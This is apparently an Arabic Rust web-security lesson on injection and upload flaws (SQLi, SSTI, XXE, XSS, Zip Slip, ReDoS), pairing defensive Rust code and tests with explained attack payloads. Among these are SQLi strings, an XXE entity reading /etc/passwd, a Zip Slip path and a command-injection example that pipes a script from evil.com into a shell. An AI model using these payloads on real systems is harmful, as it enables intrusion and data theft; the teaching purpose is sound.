# 6.4 الحقن وتنفيذ الشيفرات ورفع الملفات (`SQLi`, `SSTI`, `XSS`, `XXE`, `Deserialization` & `ReDoS`)

تنشأ جميع ثغرات **الحقن (`Injection`)** من خلل معماري واحد: **دمج البيانات غير الموثوقة مع بنية التعليمات (Code/Query/Template/Command/Path)** في سلسلة نصية واحدة قبل تحليلها؛ والحل الجذري في Rust هو فصل البيانات عن البنية بواسطة **الأنواع الصارمة** — استعلامات معلَّمة (`sqlx::query!`)، قوالب مُترجَمة وقت البناء (`Askama`)، تمرير وسائط العمليات كمصفوفة (`Command::arg`)، ترميز سياقي (`ammonia`)، وتحقق صارم من البايتات السحرية (`Magic Bytes`) ومسارات الأرشيف.

**خريطة الدرس:** نبدأ بنموذج Rust يجمع الدفاعات الحرجة (قائمة بيضاء `enum` لمعرّفات SQL الديناميكية، حماية `Path Traversal`/`Zip Slip`، فحص `Magic Bytes` لرفع الملفات، وترميم HTML السياقي)، ثم نستعرض الحزم الإنتاجية (`sqlx`, `Askama`, `ammonia`, `regex`)، ثم نفصّل كل فئة هجوم بدقة: `Blind SQLi`، `NoSQL/LDAP/XPath`، `SSTI → RCE`، `Command Injection`، `XXE`، `Path Traversal & Zip Slip`، **التغطية الكاملة لـ `XSS` (بما فيها SVG/`.docx` وCSP/WAF Bypass)**، أمن رفع الملفات، `Prototype Pollution`، `Insecure Deserialization`، و`ReDoS`.

> **تطبيق ومختبر عملي مرافق:** راجع التنفيذ المرجعي لقوائم سماح `ORDER BY` وحلّ المسارات الآمن وترميم `HTML` وفحص `Magic Bytes` وتجريد `EXIF` في [`src/injection.rs`](../examples/level-06-web-security/src/injection.rs) ضمن [`level-06-web-security`](../examples/level-06-web-security/) عبر:
> `cargo test --manifest-path examples/Cargo.toml -p level-06-web-security`
>
> **مختبر بداية عملي (`Starter Lab`):** طبّق التمارين 3–6 (`safe_join_relative_path`، `SortColumn`/`OrderByClause`، `escape_html`، و`validate_image_magic_bytes`) في [`src/injection_csrf.rs`](../exercises/ex-06-web-security/src/injection_csrf.rs) ضمن `ex-06-web-security` عبر:
> `cargo test --manifest-path exercises/Cargo.toml -p ex-06-web-security`

## مثال عملي: قائمة بيضاء `enum` لـ SQL، منع `Zip Slip`، وفحص `Magic Bytes`

```rust
use std::path::{Component, Path, PathBuf};

// 1) منع SQLi في المعرّفات الديناميكية (ORDER BY لا يقبل معاملات $1 في SQL!) عبر enum مغلق
#[derive(Clone, Copy)]
enum SortColumn { CreatedAt, Price }

impl SortColumn {
    fn from_user(raw: &str) -> Result<Self, &'static str> {
        match raw {
            "created_at" => Ok(Self::CreatedAt),
            "price" => Ok(Self::Price),
            _ => Err("invalid sort column"),
        }
    }
    fn as_sql_ident(self) -> &'static str {
        match self { Self::CreatedAt => "created_at", Self::Price => "price" }
    }
}

// 2) منع Path Traversal و Zip Slip: رفض أحرف التحكم، الشرطات العكسية، المسارات المطلقة، وبادئات الأقراص (C:) و `..`
fn safe_enclosed_join(base: &Path, untrusted_rel: &str) -> Result<PathBuf, &'static str> {
    if untrusted_rel.is_empty()
        || untrusted_rel.chars().any(char::is_control)
        || untrusted_rel.contains('\\')
        || untrusted_rel.starts_with('/')
    {
        return Err("path traversal / zip slip blocked");
    }
    let rel = Path::new(untrusted_rel);
    let mut clean = PathBuf::new();
    for comp in rel.components() {
        match comp {
            Component::Normal(part) => {
                if part.to_string_lossy().contains(':') {
                    return Err("drive prefix blocked");
                }
                clean.push(part);
            }
            Component::CurDir => {}
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err("path traversal / zip slip blocked");
            }
        }
    }
    if clean.as_os_str().is_empty() {
        return Err("empty path");
    }
    Ok(base.join(clean))
}

// 3) فحص أوّلي لـ Magic Bytes بدل الوثوق بالامتداد أو Content-Type
// تنبيه: هذا الفحص وحده لا يمنع ملفات HTML Polyglot (مثل <img onerror=...>)؛
// في الإنتاج يجب إعادة ترميز الصورة وتقديمها مع X-Content-Type-Options: nosniff و Content-Disposition: attachment.
#[derive(Debug, PartialEq, Eq)]
enum SafeImageKind { Png, Jpeg }

fn sniff_safe_image(bytes: &[u8]) -> Result<SafeImageKind, &'static str> {
    if bytes.starts_with(&[0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A]) {
        Ok(SafeImageKind::Png)
    } else if bytes.starts_with(&[0xFF, 0xD8, 0xFF]) {
        Ok(SafeImageKind::Jpeg)
    } else {
        Err("unsupported magic bytes")
    }
}

// 4) ترميز HTML السياقي لمنع Reflected/Stored XSS
fn escape_html(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for ch in input.chars() {
        match ch {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#x27;"),
            _ => out.push(ch),
        }
    }
    out
}

fn main() {
    let col = SortColumn::from_user("price").unwrap();
    assert_eq!(col.as_sql_ident(), "price");
    assert!(SortColumn::from_user("price; DROP TABLE users--").is_err());

    let base = Path::new("/var/app/uploads");
    assert_eq!(safe_enclosed_join(base, "avatars/u1.png").unwrap(), PathBuf::from("/var/app/uploads/avatars/u1.png"));
    assert!(safe_enclosed_join(base, "../../etc/passwd").is_err());
    assert!(safe_enclosed_join(base, "/etc/shadow").is_err());
    assert!(safe_enclosed_join(base, "..\\..\\etc\\passwd").is_err());
    assert!(safe_enclosed_join(base, "C:evil.txt").is_err());
    assert!(safe_enclosed_join(base, "pic\0.png").is_err());

    assert_eq!(sniff_safe_image(&[0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A, 0]), Ok(SafeImageKind::Png));
    assert!(sniff_safe_image(b"<svg onload=alert(1)>").is_err());

    assert_eq!(escape_html("<img src=x onerror=alert(1)>"), "&lt;img src=x onerror=alert(1)&gt;");
    println!("SQL enum, Zip Slip, Magic Bytes & HTML escape verified");
}
```

### الحزم الإنتاجية في Rust (`sqlx`, `Command`, `Askama`, `ammonia`, `regex`)

```rust,ignore
// [خارجي: يتطلب sqlx, ammonia, regex, std::process::Command]
use std::process::Command;

// ✅ Command Injection Prevention: تمرير كل وسيط كعنصر مستقل بلا غلاف shell (لا sh -c!)
fn run_pdf_info(safe_file: &std::path::Path) -> std::io::Result<std::process::Output> {
    Command::new("/usr/bin/pdfinfo")
        .arg("--") // إنهاء خيارات العلم لمنع Argument Injection مثل --help أو -o
        .arg(safe_file)
        .output()
}

// ✅ تعقيم HTML الغني (Rich Text) عبر ammonia بقائمة بيضاء صارمة تبدأ فارغة بدل Regex
fn sanitize_user_html(dirty: &str) -> String {
    ammonia::Builder::empty()
        .add_tags(&["b", "i", "code", "p"])
        .clean(dirty)
        .to_string()
}

// ✅ محرك regex في Rust يضمن تعقيدًا خطيًا O(n) بلا تراجع (Backtracking) -> مناعة ضد ReDoS!
fn match_linear_time(input: &str) -> bool {
    let re = regex::Regex::new(r"^(a+)+$").unwrap();
    re.is_match(input) // يعمل في ميكروثوانٍ حتى على "a".repeat(100_000) + "!"
}
```

### خطأ قريب (Near-Miss): تمرير اسم عمود ديناميكي (`String`) حيث يُشترط `enum` ثابت

```rust
enum SortColumn { CreatedAt, Price }
fn build_order_clause(col: SortColumn) -> &'static str {
    match col { SortColumn::CreatedAt => "ORDER BY created_at", SortColumn::Price => "ORDER BY price" }
}

fn main() {
    let user_sort = String::from("created_at; SELECT pg_sleep(5)--");
    // ❌ محاولة تمرير مدخل المستخدم النصي مباشرة بدل تحويله عبر SortColumn::from_user
    let _ = build_order_clause(user_sort); // E0308: expected `SortColumn`, found `String`
}
```

**لماذا يفشل؟** المترجم يفرض المرور عبر قائمة بيضاء مغلقة (`SortColumn`)؛ لأن المعاملات المربوطة (`$1`) في SQL لا تصلح لأسماء الأعمدة والجداول، فإن حصرها بـ `enum` يمنع **Time-based Blind SQLi** في جملة `ORDER BY` وقت الترجمة.

---

## تشريح ثغرات الحقن وتنفيذ الشيفرات ورفع الملفات

### 1. حقن `SQL` (`Union` / `Error` / `Blind`) وحقن `NoSQL` / `LDAP` / `XPath`

- **`Union-based SQLi`:** عندما تعود نتائج الاستعلام مباشرةً في الصفحة، يدمج المهاجم استعلامًا ثانيًا عبر `' UNION SELECT username, password_hash FROM users--` (بعد مطابقة عدد الأعمدة وأنواعها) لسحب جداول كاملة في استجابة واحدة.
- **`Error-based SQLi`:** عندما يعرض الخادم أخطاء قاعدة البيانات الخام، يجبر المهاجم القاعدة على إطلاق خطأ تحويل نوع يحمل البيانات السرية داخل رسالة الخطأ مثل `' AND 1=CAST((SELECT current_user) AS INT)--`.
- **`Boolean-based Blind SQLi`:** لا يعرض التطبيق أخطاء SQL ولا نتائج الاستعلام، لكنه يغيّر استجابته (مثل `200 OK` مقابل `404` أو «موجود» مقابل «غير موجود») عند حقن شرط منطقي مثل `' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a'--` فيستخرج المهاجم البيانات حرفًا بحرف.
- **`Time-based Blind SQLi`:** عندما تكون الاستجابة متطابقة دائمًا، يحقن المهاجم تأخيرًا شرطيًا مثل `'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--` ويقيس زمن الاستجابة لاستخراج القاعدة كاملة.
- **الدفاع في Rust:** استخدام الاستعلامات المعلَّمة (`sqlx::query!` أو `libsql::params!`) لكل قيمة، و`enum` مغلق لكل اسم عمود/جدول/اتجاه ترتيب (`ASC`/`DESC`).
- **`NoSQL Injection`:** تمرير JSON غير مقيّد النوع إلى MongoDB مثل `{"username": {"$ne": ""}, "password": {"$ne": ""}}` لتجاوز تسجيل الدخول؛ في Rust، فك التسلسل إلى `struct LoginDto { username: String, password: String }` يرفض كائنات `$ne`/`$gt` تلقائيًا عند الطبقة الأولى!
- **`LDAP` و`XPath` Injection:** حقن `*)(uid=*))(|(uid=*` في استعلامات LDAP أو `' or '1'='1` في XPath؛ الدفاع هو ترميز الأحرف الخاصة وفق RFC 4515 لـ LDAP واستخدام استعلامات XPath معلَّمة (`XPath variables`) بدل دمج السلاسل.

### 2. `SSTI → RCE`، `Command Injection`، و`XXE`

| الثغرة | آلية الاستغلال | الدفاع الجذري في Rust |
| --- | --- | --- |
| **`SSTI → RCE`** (حقن قوالب الخادم) | تمرير مدخل المستخدم كقالب (`{{7*7}}` ثم استدعاء دوال النظام في Jinja2/Twig/Handlebars) فيُنفَّذ كشيفرة على الخادم | استخدام قوالب **مُترجَمة وقت البناء** مثل **`Askama`** (`#[derive(Template)]`) التي تترجم القالب إلى كود Rust قبل النشر وتُرمّز HTML تلقائيًا، وعدم تمرير مدخل المستخدم كسلسلة قالب أبدًا |
| **`Command Injection`** | استدعاء `sh -c "convert " + filename`؛ فيرسل المهاجم `a.png; curl evil.com/sh \| sh` | استخدام `std::process::Command::new("/usr/bin/convert").arg("--").arg(path)` دون `sh -c` أبدًا (يمرر الوسائط مباشرة إلى `execve` بلا تفسير غلاف) |
| **`XXE`** (الكيانات الخارجية في XML) | حقن `<!DOCTYPE x [<!ENTITY f SYSTEM "file:///etc/passwd">]><r>&f;</r>` لقراءة ملفات الخادم أو تنفيذ SSRF أو هجوم **Billion Laughs** (DoS) | استخدام محلّلات XML آمنة افتراضيًا في Rust مثل **`quick-xml`** أو **`roxmltree`** (لا تحل الكيانات الخارجية ولا تقرأ الملفات/الشبكة افتراضيًا) وتعطيل DTD تمامًا |

### 3. اجتياز المسار (`Path Traversal`)، التضمين المحلي للملفات (`LFI`)، وانزلاق الأرشيف (`Zip Slip`)

- **`Path Traversal`:** إرسال `../../../../etc/passwd` أو `%2e%2e%2f` لقراءة ملفات خارج الدليل المسموح.
- **التضمين المحلي للملفات (`Local File Inclusion — LFI`):** تمرير معامل مستخدم (مثل `?lang=../../etc/passwd` أو `?template=...`) لتحديد ملف يُقرأ أو يُضمَّن في الاستجابة/القالب، ما يكشف أسرار النظام (مثل `/proc/self/environ`) أو يرقى إلى `RCE` عبر تسميم السجلات (`Log Poisoning`). في Rust، لا تمرّر مسارًا خامًا إلى `fs::read`؛ حوّل المعامل إلى **`enum` قائمة بيضاء مغلقة** (مثل `Locale::Ar | Locale::En`) أو قيّده عبر `safe_enclosed_join` + `canonicalize` + `cap-std`.
- **`Zip Slip`:** ملف `.zip` أو `.tar` يحوي مدخلًا باسم `../../../../var/www/shell.php` أو رابطًا رمزيًا (`Symlink`) يشير إلى `/etc/cron.d/`؛ عند فك الضغط الساذج يكتب المهاجم فوق ملفات النظام!
- **الدفاع في Rust:** استخدام `zip::ZipFile::enclosed_name()` (التي ترفض `..` والمسارات المطلقة)، رفض الروابط الرمزية (`!file.is_symlink()`)، والتحقق بعد `fs::canonicalize()` أن المسار النهائي يبدأ بـ `canonical_base` (`starts_with`)، أو استخدام حزمة `cap-std` القائمة على القدرات (`Capability-Based FS`).

### 4. التغطية الكاملة لثغرات `XSS` (جميع الأنواع وتجاوزات `CSP` و`WAF`)

| نوع `XSS` | آلية الهجوم | الدفاع الهندسي الدقيق |
| --- | --- | --- |
| **`Stored XSS`** | حفظ حمولة خبيثة في قاعدة البيانات (تعليق، اسم، ملف) فتُنفَّذ في متصفح كل زائر | ترميز سياقي عند الإخراج (HTML/Attribute/JS/URL) + تعقيم HTML الغني عبر **`ammonia`** |
| **`Reflected XSS`** | عكس معامل من الرابط (`?q=<script>...`) مباشرة في صفحة HTML | عدم حقن أي مدخل خام في HTML؛ تعيين `Content-Type: application/json` + `X-Content-Type-Options: nosniff` في واجهات API |
| **`DOM XSS`** | شيفرة JavaScript في المتصفح تكتب `location.hash` داخل `innerHTML` أو `eval` أو `document.write` دون مرور بالخادم | استخدام `textContent` بدل `innerHTML`، وتفعيل **Trusted Types** في `CSP` |
| **`Stored XSS via File Extension` (`.docx` / `SVG`)** | رفع ملف **SVG** يحوي `<script>` أو `<svg onload=alert(1)>` أو أرشيف **`.docx`** (وهو ZIP يحوي XML) يُقدَّم بنفس الأصل (`same-origin`) فيُنفّذه المتصفح كصفحة نشطة! | تقديم الملفات المرفوعة من **نطاق معزول منفصل (`usercontent.example-cdn.com`)** + `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff` + `Content-Security-Policy: default-src 'none'; sandbox` |
| **`Stored XSS via CSRF`** | إجبار الضحية أو المشرف عبر `CSRF` على حفظ حمولة `XSS` في ملف شخصي أو إعداد نظام، أو تصعيد `Self-XSS` (راجع [6.3 أنماط هجوم CSRF](03-csrf-clickjacking-cors-and-cswsh.md)) | دمج حماية `CSRF` (`HMAC Double-Submit` / `Synchronizer Token`) مع ترميز المخرجات السياقي و`CSP` الصارم |
| **`XSS with CSP Bypass`** | تجاوز سياسة `CSP` ضعيفة تحتوي `'unsafe-inline'` أو قائمة بيضاء لنطاقات CDN تستضيف نقاط **JSONP** أو مكتبات Angular قديمة (`https://cdn.example.com/jsonp?callback=alert`) | استخدام **Strict CSP** مبني على **`nonce-<CSPRNG>`** عشوائي لكل طلب أو **`sha256-...`** + `'strict-dynamic'` و`object-src 'none'` و`base-uri 'none'` (بلا `'unsafe-inline'` وبلا قوائم نطاقات CDN عريضة) |
| **`XSS WAF Bypass`** | تجاوز مرشّحات Regex/WAF عبر الترميز المزدوج، أحرف التحكم، أو **Mutation XSS (`mXSS`)** حيث يعيد محلّل HTML في المتصفح تشكيل وسم بريء مثل `<math><mtext><style>` إلى `<script>` | **لا تعتمد على WAF كخط دفاع أول**؛ عالج الجذر بترميز سياقي صارم + تعقيم مبني على محلّل HTML5 حقيقي (`ammonia` المبنية على `html5ever`) |

### 5. أمن رفع الملفات (`File Upload Security`)

- **الملفات متعددة الأوجه (`Polyglots`):** ملف واحد صالح كصورة `GIF89a` **و**كشيفرة JavaScript/HTML (`GIF89a/*<script>alert(1)</script>*/`)! فحص الامتداد وحده أو `Content-Type` (الذي يزوره العميل) يفشل تمامًا.
- **حزمة الدفاع الخماسية لرفع الملفات:**
  1. التحقق من **`Magic Bytes`** (توقيع الملف الثنائي) + **إعادة ترميز الصورة (`Re-encoding`)** لتدمير أي حمولة Polyglot أو `EXIF`.
  2. توليد **اسم ملف عشوائي (`UUIDv4`)** وتجاهل اسم الملف القادم من العميل (منع `Path Traversal` وحقن الامتدادات).
  3. منع تنفيذ `SVG` و`.html` و`.docx` داخل الأصل الرئيسي؛ فرض **`Content-Disposition: attachment`** و**`X-Content-Type-Options: nosniff`** (لمنع المتصفح من تخمين النوع `MIME Sniffing`).
  4. تخزين الملفات وتقديمها من **نطاق تخزين معزول (`Sandbox Domain`)** بلا كوكيز جلسة.
  5. فرض سقف صارم لحجم الملف ومعدل الرفع (منع ملء القرص و`Zip Bombs`).

### 6. `Prototype Pollution`، `Insecure Deserialization`، و`ReDoS`

- **`Prototype Pollution`:** في تطبيقات Node.js/JS الأمامية، دمج كائنات JSON تحتوي `__proto__` أو `constructor.prototype` يلوّث جميع الكائنات في وقت التشغيل (مما يؤدي إلى DOM XSS أو تجاوز صلاحيات). في Rust لا يوجد Prototype Chain أصلًا، لكن خوادم Rust التي تمرّر JSON إلى واجهات JS يجب أن ترفض مفاتيح `__proto__`/`constructor`/`prototype` عبر DTOs صارمة (`#[serde(deny_unknown_fields)]`).
- **`Insecure Deserialization`:** في Java/PHP/Python (`pickle`), فك تسلسل كائنات عشوائية يستدعي سلاسل `Gadget Chains` تؤدي إلى **RCE**. في Rust (`serde`) لا يوجد تنفيذ شيفرة تلقائي أثناء `Deserialize`، لكن تبقى مخاطر **تضخّم الذاكرة (`OOM`)** و**العمق المفرط (`Stack Overflow`)** في JSON/Bincode غير المحدود (مثل حقل طول `Vec` بقيمة `u64::MAX` في `bincode` بلا حد!) — الحل هو فرض `bincode::Options::with_limit` وسقف عمق التكرار وحجم جسم الطلب (`RequestBodyLimitLayer`).
- **`ReDoS` (هجوم تعبيرات نمطية تراجعية):** محركات Regex التراجعية (`PCRE`/JS/Python) تنهار بزمن أسي `O(2^n)` أمام أنماط متداخلة مثل `^(a+)+$` فتجمّد الخادم بالكامل. **ميزة Rust الجوهرية:** حزمة **`regex`** القياسية في Rust مبنية على آلات حالات **NFA/DFA خطية الزمن `O(m × n)`** بلا تراجع (`No Backtracking`) — أي مناعة رياضية ضد `ReDoS`! (احذر: حزمة `fancy-regex` التي تضيف Backreferences تعيد خطر التراجع).

---

## لماذا يعمل هكذا ومتى يتوقف؟

- **لماذا تتفوّق `ammonia` على تعقيم Regex؟** لأن HTML ليس لغة منتظمة (`Regular Language`)؛ أي Regex يمكن خداعه بـ `mXSS` أو وسوم غير مغلقة. `ammonia` تحلّل المستند بنفس محلّل HTML5 الخاص بمحرك Servo (`html5ever`) ثم تعيد تسلسل شجرة DOM النظيفة فقط.
- **متى يتوقف `escape_html` وحده؟** `escape_html` يحمي داخل جسم الوسم (`<div>HERE</div>`) وداخل قيم الخصائص المقتبسة (`title="HERE"`), لكنه **لا يحمي** داخل سياق `href="HERE"` حيث يمرر المهاجم `javascript:alert(1)`! في سياق الروابط، يجب التحقق من أن البروتوكول هو `https://` أو `http://` أو `mailto:` حصرًا.

## خطأ شائع

> **الخطأ:** السماح برفع ملفات `SVG` كـ «صور آمنة» وتقديمها بـ `Content-Type: image/svg+xml` على نفس نطاق التطبيق، أو استخدام `sh -c` مع `Command::new` لتشغيل أداة سطر أوامر، أو تصفية `<script>` بـ `.replace("<script>", "")` (التي يتجاوزها `<scr<script>ipt>`!).
> **التصحيح:** عامِل `SVG` كـ HTML قابل للتنفيذ (قدّمه من نطاق معزول مع `sandbox` CSP أو حوّله لصورة نقطية)، استدعِ البرامج مباشرة بـ `Command::new(bin).arg(...)`، واستخدم ترميزًا سياقيًا أو `ammonia` بدل الاستبدال النصي.

## توقّع النتيجة

لماذا يتجاوز رابط `javascript:alert(1)` دالة `escape_html` وكيف يمنعه فحص البروتوكول؟

```rust
fn safe_href(url: &str) -> Option<&str> {
    let trimmed = url.trim();
    if trimmed.starts_with("https://") || trimmed.starts_with("http://") {
        Some(trimmed)
    } else {
        None
    }
}

fn main() {
    for u in ["https://example.com", "javascript:alert(1)", "  JaVaScRiPt:alert(1)"] {
        println!("{u:?} => {:?}", safe_href(u));
    }
}
```

<details><summary>تحقق من توقعك</summary>

سيطبع `Some("https://example.com")` ثم `None` ثم `None`. `javascript:alert(1)` لا يحتوي على `<` أو `>` أو `"` فلا يغيّره `escape_html` إطلاقًا؛ فقط قائمة بيضاء صريحة للبروتوكولات (`https://`/`http://`) تمنع حقن `XSS` في سمات `href` و`src`.
</details>

## تحدي

اكتب دالة `validate_upload(filename: &str, bytes: &[u8], max_bytes: usize) -> Result<(&'static str, &'static str), &'static str>` تتحقق من:
1. حجم الملف لا يتجاوز `max_bytes` وليس فارغًا، واسم الملف خالٍ من فواصل المسار (`..`, `/`, `\`).
2. فحص أوّلي لـ `Magic Bytes` لقبول `PNG` أو `JPEG` فقط، مع مرشّح تعليمي يرفض وسوم `<script` أو `<svg` (مع الانتباه أن `Magic Bytes` وقائمة الحظر النصية **لا توقفان** حمولات HTML Polyglot مثل `<img onerror=...>`: في الإنتاج **يجب** إعادة ترميز الصورة عبر حزمة `image` وتقديمها مع ترويستَي `X-Content-Type-Options: nosniff` و`Content-Disposition: attachment`).
3. إرجاع زوج `(safe_content_type, content_disposition)` حيث تكون `content_disposition` دائمًا `"attachment"` لمنع التنفيذ المباشر في المتصفح (إلى جانب `X-Content-Type-Options: nosniff`).
اختبر رفع PNG سليم، وملف SVG متخفٍ بامتداد `.png`، وملف PNG Polyglot يحوي `<script>`، وملف يتجاوز الحجم في `main`.

<details><summary>الحل المقترح</summary>

```rust
fn contains_ascii_case_insensitive(haystack: &[u8], needle: &[u8]) -> bool {
    haystack
        .windows(needle.len())
        .any(|win| win.eq_ignore_ascii_case(needle))
}

fn validate_upload(
    filename: &str,
    bytes: &[u8],
    max_bytes: usize,
) -> Result<(&'static str, &'static str), &'static str> {
    if bytes.is_empty() || bytes.len() > max_bytes {
        return Err("invalid file size");
    }
    if filename.contains("..") || filename.contains('/') || filename.contains('\\') {
        return Err("invalid filename");
    }
    // فحص تعليمي أولي لوسوم <script> و <svg> فقط — لا يوقف وحده حمولات HTML Polyglot مثل <img onerror=...>؛
    // في الإنتاج: أعد ترميز الصورة (مثلاً عبر حزمة image) وقدّمها مع X-Content-Type-Options: nosniff و Content-Disposition: attachment
    if contains_ascii_case_insensitive(bytes, b"<script")
        || contains_ascii_case_insensitive(bytes, b"<svg")
    {
        return Err("disallowed markup rejected");
    }
    if bytes.starts_with(&[0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A]) {
        Ok(("image/png", "attachment"))
    } else if bytes.starts_with(&[0xFF, 0xD8, 0xFF]) {
        Ok(("image/jpeg", "attachment"))
    } else {
        Err("disallowed magic bytes")
    }
}

fn main() {
    let png = [0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A, 0x00];
    assert_eq!(validate_upload("avatar.png", &png, 1024), Ok(("image/png", "attachment")));
    // ملف SVG يحاول التخفي بامتداد .png -> مرفوض
    assert!(validate_upload("evil.png", b"<svg onload=alert(1)>", 1024).is_err());
    // ملف PNG Polyglot يحوي وسم <script> -> مرفوض
    let mut polyglot = png.to_vec();
    polyglot.extend_from_slice(b"<ScRiPt>alert(1)</script>");
    assert!(validate_upload("poly.png", &polyglot, 1024).is_err());
    // ملف يتجاوز السقف -> مرفوض
    assert!(validate_upload("big.png", &png, 4).is_err());
    println!("Upload validator verified");
}
```

</details>

---

- افصل البيانات عن التعليمات دائمًا: استعلامات معلَّمة + `enum` لمعرّفات SQL، قوالب مُترجَمة بـ `Askama` (لمنع `SSTI`)، و`Command::new().arg()` بلا `sh -c` (لمنع `Command Injection`).
- قاوم **`XSS`** بالترميز السياقي + فحص بروتوكولات الروابط + **`ammonia`** (لـ HTML الغني) + **Strict Nonce-based CSP**؛ واعزل الملفات المرفوعة (`SVG`/`.docx`) على نطاق منفصل مع `Magic Bytes` و`Content-Disposition: attachment` و`nosniff`.
- استخدم `enclosed_name()` وفحص مكونات المسار لمنع **Path Traversal / Zip Slip**، وحدود الحجم والعمق في `serde`/`bincode`، واستفد من ضمان الزمن الخطي `O(n)` في حزمة **`regex`** لهزيمة **ReDoS** رياضيًا.

**المصادر:** [OWASP Injection & XSS Prevention Cheat Sheets](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html), [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html), [PortSwigger SQLi, SSTI, XSS, XXE & Path Traversal Labs](https://portswigger.net/web-security/all-labs), [W3C Content Security Policy Level 3](https://www.w3.org/TR/CSP3/), [`docs.rs/ammonia`](https://docs.rs/ammonia/), [`docs.rs/regex`](https://docs.rs/regex/), [`docs.rs/askama`](https://docs.rs/askama/) | **السابق:** [6.3 تزوير الطلبات عبر المواقع والدفاع متعدد الطبقات](03-csrf-clickjacking-cors-and-cswsh.md) | **التالي:** [6.5 هجمات البروتوكولات والذاكرة المخبأة والتزامن و`GraphQL`](05-protocol-ssrf-cache-race-and-graphql.md)
